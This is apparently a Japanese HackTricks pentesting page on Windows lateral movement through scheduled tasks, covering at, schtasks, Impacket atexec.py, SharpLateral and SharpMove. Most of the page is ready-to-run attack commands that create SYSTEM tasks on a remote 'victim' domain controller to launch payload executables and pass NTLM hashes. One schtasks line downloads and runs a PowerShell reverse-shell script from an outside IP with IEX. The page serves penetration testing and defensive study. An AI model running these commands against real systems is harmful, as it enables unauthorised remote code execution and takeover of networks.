# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>仕組み

Windows ホストへの管理者アクセス権があれば、オペレーターはリモートでスケジュールされたタスクを作成して開始できます。`/S` オプションでリモートホストを指定し、必要に応じて `/U` と `/P` でタスク作成時の認証情報を指定します。また、`/RU` でタスクの実行アカウントを指定します。`/TR` で指定するコマンドは、リモートシステム上に存在している必要があります。<sup>[[1]](#references)</sup>

古い `at` コマンドも、Schedule サービスが実行中であれば、リモートホスト上のコマンドをスケジュールできます。スケジュールされたジョブはサービスアカウントで実行され、一般的には `SYSTEM` です。<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

タスクを作成してから開始します：

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

例：

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

毎週繰り返すタスクでは、有効な週次スケジュールを使用し、曜日を明示的に指定します：

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

タスクのアクションで PowerShell を直接呼び出すこともできます。以下はラボ環境での例で、スクリプトをダウンロードして実行します。ペイロードは、評価で使用を許可されたインフラストラクチャ上でのみホストしてください：

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket の `atexec.py` は、Task Scheduler サービスを介したリモートコマンド実行を自動化し、パスワード、NTLM ハッシュ、または Kerberos 認証を受け付けます。<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>SMB経由のImpacket `atexec`

タスクスケジューラ経由でコマンドを実行します（SMB経由で _\pipe\atsvc_ を使用）。\
**kali**では、/usr/share/doc/python3-impacket/examples/にあります。

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateralとSharpMove

SharpLateral は、スケジュールされたタスクを使った実行方法を提供します：<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove は、Task Scheduler を使った別の実装を提供します：<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

詳細については、[**silver ticket を使った schtasks の使用方法**](../active-directory-methodology/silver-ticket.md#host)をご覧ください。

使用後はテスト用タスクを削除します：

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft Learn - schtasks の作成](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - `at` コマンド](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
